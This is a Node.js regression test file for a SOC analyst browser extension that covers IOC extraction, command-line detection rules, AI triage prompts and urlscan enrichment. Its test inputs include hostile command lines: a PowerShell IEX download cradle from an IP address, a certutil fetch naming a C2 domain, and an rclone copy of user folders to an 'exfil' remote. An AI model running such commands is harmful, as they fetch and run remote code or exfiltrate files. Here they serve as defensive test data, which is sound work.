'use strict';
/**
 * SOC Analyst Toolkit - integration review regression tests.
 *
 * Seams between the merged audit branches (bg, content, extract, cmdline,
 * popup): each test pins a defect that only showed once the branches met.
 * Loads the real popup.js / background.js / triage_prompt.js through the
 * harnesses. Run with: node tests/verify_review_audit.js
 */

const assert = require('assert');
const path = require('path');
const { loadPopupToolkit } = require('./popup_harness.js');

const ROOT = path.join(__dirname, '..');
let passed = 0;
let failed = 0;

function test(name, fn) {
  return Promise.resolve()
    .then(fn)
    .then(() => {
      console.log('[PASS]', name);
      passed++;
    })
    .catch((e) => {
      console.error('[FAIL]', name);
      console.error('  ', e && e.message ? e.message : e);
      failed++;
    });
}

(async () => {
  const harness = await loadPopupToolkit(ROOT);
  const { toolkit } = harness;
  const values = (iocs) => iocs.map((i) => i.value);

  // ---------------------------------------------------------------- cmdline x extract
  console.log('\n--- cmdline pivot vs new file/path IOC types ---');

  await test('cmdline rule pivot ranks network indicators before file paths', () => {
    const r = toolkit.analyzeCommandLine(String.raw`certutil -urlcache -split -f C:\a\1.exe C:\b\2.exe C:\c\3.exe C:\d\4.exe C:\e\5.exe C:\f\6.exe evil-c2.com`);
    const hit = r.matched.find((m) => m.id === 'certutil-fetch');
    assert.ok(hit, 'certutil-fetch must match');
    assert.strictEqual(hit.iocs[0] && hit.iocs[0].value, 'evil-c2.com', 'domain first: ' + values(hit.iocs).join(' | '));
    assert.ok(hit.iocs.length <= 5);
    const rc = toolkit.analyzeCommandLine(String.raw`rclone.exe copy C:\Users\bob\Documents C:\Users\bob\Desktop C:\Users\bob\Downloads C:\Shares C:\Finance mega:exfil --mega-host transfer.example-c2.net`);
    const rhit = rc.matched.find((m) => m.id === 'rclone-exfil');
    assert.ok(rhit && values(rhit.iocs).includes('transfer.example-c2.net'), 'rclone pivot: ' + (rhit && values(rhit.iocs).join(' | ')));
  });

  await test('cmdline rule pivot keeps source order within a rank', () => {
    const r = toolkit.analyzeCommandLine("powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://45.137.21.9/a.ps1')\"");
    const hit = r.matched.find((m) => m.id === 'cradle-combo');
    assert.strictEqual(JSON.stringify(values(hit.iocs).slice(0, 2)), JSON.stringify(['http://45.137.21.9/a.ps1', '45.137.21.9']));
  });

  await test('Windows paths in quote-separated cmdline statements are all extracted', () => {
    const got = values(toolkit.extractIOCs(String.raw`$p='C:\Windows\Temp\a.ps1';$q='C:\Users\Public\b.dll';$r='C:\ProgramData\c.exe'`));
    for (const v of [String.raw`C:\Windows\Temp\a.ps1`, String.raw`C:\Users\Public\b.dll`, String.raw`C:\ProgramData\c.exe`]) {
      assert.ok(got.includes(v), `missing ${v}: ${got.join(' | ')}`);
    }
    const semi = values(toolkit.extractIOCs(String.raw`copy C:\a\b.dll C:\x;C:\c\d.dll`));
    assert.ok(semi.includes(String.raw`C:\x`) && semi.includes(String.raw`C:\c\d.dll`), semi.join(' | '));
    assert.ok(!semi.some((v) => v.includes(';')), 'no path may span a ; separator: ' + semi.join(' | '));
  });

  await test('unquoted Windows paths keep apostrophes and spaced segments', () => {
    const got = values(toolkit.extractIOCs(String.raw`ran C:\Users\O'Brien\AppData\x.exe and C:\Program Files\Vendor\app.exe`));
    assert.ok(got.includes(String.raw`C:\Users\O'Brien\AppData\x.exe`), got.join(' | '));
    assert.ok(got.includes(String.raw`C:\Program Files\Vendor\app.exe`), got.join(' | '));
  });

  // ---------------------------------------------------------------- popup x extract
  console.log('\n--- copy-by-type vs new extract types ---');

  await test('Copy all Crypto / MITRE / IPs follow the row category, not a type-label list', async () => {
    const row = (value, type, category) => ({
      dataset: { type: category, value },
      querySelector: (sel) => (sel === '.ioc-type' ? { textContent: type } : sel === '.ioc-value' ? { textContent: ` ${value} ` } : null),
    });
    harness.document.__setQuerySelectorAll('.ioc-item', [
      row('bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq', 'Bitcoin', 'crypto'),
      row('LdP8Qox1VAhCzLJNqrr74YovaWYyNBUWvL', 'Litecoin', 'crypto'),
      row('TNPeeaaFB7K9cmo4uQpcU32zGK8G1NYqeL', 'Tron', 'crypto'),
      row('T1059', 'MITRE', 'mitre'),
      row('TA0001', 'MITRE Tactic', 'mitre'),
      row('8.8.8.8', 'IPv4', 'ip'),
      row('1.2.3.4:4444', 'IP:Port', 'network'),
    ]);
    const copied = [];
    const orig = toolkit.copyToClipboard;
    toolkit.copyToClipboard = (text) => { copied.push(text); };
    try {
      toolkit.copyIOCsByType('crypto');
      toolkit.copyIOCsByType('mitre');
      toolkit.copyIOCsByType('ip');
    } finally {
      toolkit.copyToClipboard = orig;
      harness.document.__setQuerySelectorAll('.ioc-item', []);
    }
    assert.strictEqual(copied[0], 'bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq\nLdP8Qox1VAhCzLJNqrr74YovaWYyNBUWvL\nTNPeeaaFB7K9cmo4uQpcU32zGK8G1NYqeL');
    assert.strictEqual(copied[1], 'T1059\nTA0001');
    assert.strictEqual(copied[2], '8.8.8.8');
  });

  // ---------------------------------------------------------------- Ask AI x extract
  console.log('\n--- Ask-AI prompt vs new IOC categories ---');

  await test('Ask-AI table files paths, keys and tokens under Other Indicators, not Hostnames, undefanged', () => {
    const { buildTriagePromptInfo } = require('../triage_prompt.js');
    const jwt = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl';
    const iocs = [
      { category: 'file', type: 'Windows Path', value: String.raw`C:\Users\bob\svch0st.exe` },
      { category: 'cloud', type: 'AWS Access Key', value: 'AKIAIOSFODNN7EXAMPLE' },
      { category: 'token', type: 'JWT', value: jwt },
      { category: 'registry', type: 'Registry Key', value: String.raw`HKLM\Software\Run\upd` },
      { category: 'network', type: 'IP:Port', value: '1.2.3.4:4444' },
      { category: 'host', type: 'Hostname', value: 'WS-FIN-022.corp.local' },
      { category: 'onion', type: 'Onion', value: 'duckduckgogg42xjoc72x3sjasowoarfbgcmvfimaftt6twagswzczad.onion' },
    ];
    const { prompt } = buildTriagePromptInfo(iocs, `token ${jwt} from 1.2.3.4:4444`, '');
    const section = (label) => {
      const at = prompt.indexOf(`**${label}**`);
      if (at < 0) return '';
      const next = prompt.indexOf('\n**', at + 4);
      return prompt.slice(at, next < 0 ? prompt.indexOf('\n---', at) : next);
    };
    const hosts = section('Hostnames');
    assert.ok(!/svch0st|AKIA|eyJ|HKLM|4444|onion/.test(hosts), 'Hostnames must only hold hostnames: ' + hosts);
    assert.ok(hosts.includes('WS-FIN-022[.]corp[.]local'), 'host category is a defanged hostname: ' + hosts);
    const other = section('Other Indicators');
    for (const v of [String.raw`C:\Users\bob\svch0st.exe`, 'AKIAIOSFODNN7EXAMPLE', jwt, String.raw`HKLM\Software\Run\upd`]) {
      assert.ok(other.includes('`' + v + '`'), `${v} must appear verbatim under Other Indicators: ${other}`);
    }
    assert.ok(section('IP:Port and CIDR').includes('1[.]2[.]3[.]4:4444'), 'IP:Port is defanged');
    assert.ok(section('Onion Services').includes('[.]onion'), 'onion is defanged');
    assert.ok(prompt.includes(`token ${jwt} from 1[.]2[.]3[.]4:4444`), 'context: JWT intact, socket defanged');
  });

  await test('Ask-AI ATT&CK links route tactics, software and groups', () => {
    const { buildTriagePromptInfo } = require('../triage_prompt.js');
    const { prompt } = buildTriagePromptInfo([
      { category: 'mitre', type: 'MITRE Tactic', value: 'TA0001' },
      { category: 'mitre', type: 'MITRE Software', value: 'S0154' },
      { category: 'mitre', type: 'MITRE Group', value: 'G0016' },
      { category: 'mitre', type: 'MITRE', value: 'T1055.001' },
    ], '', '');
    for (const link of ['https://attack.mitre.org/tactics/TA0001', 'https://attack.mitre.org/software/S0154',
      'https://attack.mitre.org/groups/G0016', 'https://attack.mitre.org/techniques/T1055/001']) {
      assert.ok(prompt.includes(link), 'missing ' + link);
    }
  });

  // ---------------------------------------------------------------- popup x bg: urlscan
  console.log('\n--- urlscan canSubmit -> urlscanSubmit end to end ---');

  await test('urlscan: no-hit enrichment offers the button; submit round-trips through background and links the report page', async () => {
    const { loadBackgroundToolkit, jsonResponse } = require('./background_harness.js');
    const bg = await loadBackgroundToolkit(ROOT);
    bg.resetState();
    bg.storageData.urlscanApiKey = 'k';
    const target = 'https://evil.example/login';
    const methods = [];
    bg.setFetchImpl((u, opts) => {
      const url = String(u);
      methods.push(`${(opts && opts.method) || 'GET'} ${url}`);
      if (url.includes('urlscan.io/api/v1/search/')) return jsonResponse({ results: [], total: 0 });
      if (url.endsWith('urlscan.io/api/v1/scan/')) return jsonResponse({ uuid: 'u-1' });
      if (url.includes('urlscan.io/api/v1/result/')) {
        return jsonResponse({ page: { domain: 'evil.example', ip: '203.0.113.9' }, verdicts: { overall: { score: 90, malicious: true, categories: ['phishing'] } } });
      }
      return jsonResponse({}, { status: 404 });
    });

    // 1. Enrichment only searches and hands the popup canSubmit.
    const { payload: agg } = await bg.dispatch({ action: 'agentEnrich', iocType: 'url', ioc: target });
    assert.ok(!methods.some((m) => m.startsWith('POST') && m.includes('urlscan')), 'enrichment must not submit: ' + methods.join('\n'));
    const us = (agg.sources || []).find((s) => s.provider === 'urlscan');
    assert.ok(us && us.canSubmit === true, 'urlscan source must carry canSubmit: ' + JSON.stringify(us));

    // 2. The popup renders the button for exactly that IOC.
    harness.document.getElementById('enrichmentDetailPanel').scrollIntoView = () => {};
    const cards = harness.document.getElementById('enrichmentSourceCards');
    toolkit.showEnrichmentPanel(agg);
    const m = /class="btn btn-small urlscan-submit-btn" data-url="([^"]*)"/.exec(cards.innerHTML);
    assert.ok(m, 'submit button rendered');
    const dataUrl = m[1].replace(/&amp;/g, '&').replace(/&quot;/g, '"').replace(/&#039;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>');
    assert.strictEqual(dataUrl, target);

    // 3. Click: popup -> runtime message -> background router -> reply -> render.
    harness.storage.set({ socConsent: { enrichment: true } });
    const origSend = harness.globals.chrome.runtime.sendMessage;
    harness.globals.chrome.runtime.sendMessage = (msg, cb) => { bg.dispatch(msg).then((r) => cb(r.payload)); };
    const out = { innerHTML: '', textContent: '' };
    const btn = { disabled: false, getAttribute: () => dataUrl, parentElement: { querySelector: () => out } };
    let res;
    try {
      res = await toolkit._submitUrlscan(btn);
    } finally {
      harness.globals.chrome.runtime.sendMessage = origSend;
      harness.storage.remove(['socConsent']);
    }
    assert.strictEqual(res && res.status, 'success', JSON.stringify(res));
    assert.ok(methods.some((x) => x.startsWith('POST') && x.endsWith('/api/v1/scan/')), 'explicit submit POSTs a scan');
    assert.ok(out.innerHTML.includes('href="https://urlscan.io/result/u-1/"'), 'links the human report page: ' + out.innerHTML);
    assert.ok(!/href="https:\/\/urlscan\.io\/api\//.test(out.innerHTML), 'must not link the JSON API: ' + out.innerHTML);
    assert.ok(!(`agent2_url_url_${target}` in bg.storageData), 'stale no-hit aggregate dropped so the next enrichment sees the scan');
  });

  // ---------------------------------------------------------------- tools x extract
  console.log('\n--- URL unfurl tool vs extraction ---');

  await test('Tools > URL "Extract URLs" trims like the analyzer (no trailing quote/paren/punctuation)', () => {
    harness.document.getElementById('urlUnfurlInput').value =
      "IEX(New-Object Net.WebClient).DownloadString('http://45.137.21.9/a.ps1'); see (http://b.com/y). hxxps[:]//evil[.]com/x, tcp://1.2.3.4:4444";
    toolkit.renderExtractedUrls();
    const html = harness.document.getElementById('urlUnfurlResults').innerHTML;
    const found = [...html.matchAll(/<span><\/span><span>([^<]*)<\/span>/g)].map((x) => x[1]);
    assert.strictEqual(JSON.stringify(found), JSON.stringify(['http://45.137.21.9/a.ps1', 'http://b.com/y', 'https://evil.com/x', 'tcp://1.2.3.4:4444']), html);
    assert.ok(html.includes('<span>URLs found</span><span>4</span>'), html);
  });

  // ---------------------------------------------------------------- graph x extract (EX-2)
  console.log('\n--- graph / Obsidian relationships vs exact-host suppression ---');

  await test('graph relationships match exact hosts, not substrings', () => {
    // Extraction keeps evil.com next to https://notevil.com/x (EX-2); the
    // graph must not then link them.
    const extracted = toolkit.extractIOCs('https://notevil.com/x evil.com admin@corp-evil.com');
    const falseEdges = toolkit.detectIOCRelationships(extracted).map((r) => `${r.source} -> ${r.target}`);
    assert.strictEqual(falseEdges.length, 0, 'no substring edges from extraction: ' + falseEdges.join(' ; '));
    const iocs = [
      { category: 'url', value: 'https://notevil.com/x' }, { category: 'url', value: 'https://a.evil.com/p' },
      { category: 'domain', value: 'evil.com' }, { category: 'domain', value: 'notevil.com' },
      { category: 'email', value: 'admin@corp-evil.com' }, { category: 'domain', value: 'corp-evil.com' },
    ];
    const rels = toolkit.detectIOCRelationships(iocs).map((r) => `${r.source} -> ${r.target}`);
    const want = [
      'https://notevil.com/x -> notevil.com',
      'https://a.evil.com/p -> evil.com',
      'admin@corp-evil.com -> corp-evil.com',
    ];
    for (const w of want) assert.ok(rels.includes(w), `missing ${w}: ${rels.join(' ; ')}`);
    assert.strictEqual(rels.length, want.length, 'no substring edges: ' + rels.join(' ; '));
  });


  // ---------------------------------------------------------------- rows x extract (new URL schemes)
  console.log('\n--- row Enrich button vs non-web URL schemes ---');

  await test('no row Enrich button for tcp:// / ftp:// / s3:// URLs (background rejects them)', () => {
    const iocs = [
      { value: 'https://evil.example/a', type: 'URL', category: 'url' },
      { value: 'tcp://1.2.3.4:4444', type: 'URL', category: 'url' },
      { value: 'ftp://files.evil.com/x.exe', type: 'URL', category: 'url' },
      { value: 's3://exfil-bucket/data', type: 'URL', category: 'url' },
    ];
    toolkit.enableGraph = false;
    const results = harness.document.getElementById('iocResults');
    const listEl = { innerHTML: '', dataset: {}, addEventListener() {} };
    results.__setQuerySelector('.ioc-list', listEl);
    harness.document.__setQuerySelector('.ioc-count', { textContent: '' });
    try {
      toolkit.displayIOCResults(iocs);
    } finally {
      results.__setQuerySelector('.ioc-list', null);
      harness.document.__setQuerySelector('.ioc-count', null);
      toolkit.enableGraph = true;
    }
    const rows = listEl.innerHTML.split('<div class="ioc-item"').slice(1);
    assert.strictEqual(rows.length, 4);
    assert.ok(rows[0].includes('row-enrich-btn'), 'https URL keeps Enrich');
    for (const r of rows.slice(1)) assert.ok(!r.includes('row-enrich-btn'), 'non-web URL must not offer Enrich: ' + r.slice(0, 80));
  });

  console.log('\nTest Summary:');
  console.log(`  Passed: ${passed}`);
  console.log(`  Failed: ${failed}`);
  console.log('========================================');
  process.exit(failed ? 1 : 0);
})().catch((e) => {
  console.error(e);
  process.exit(1);
});
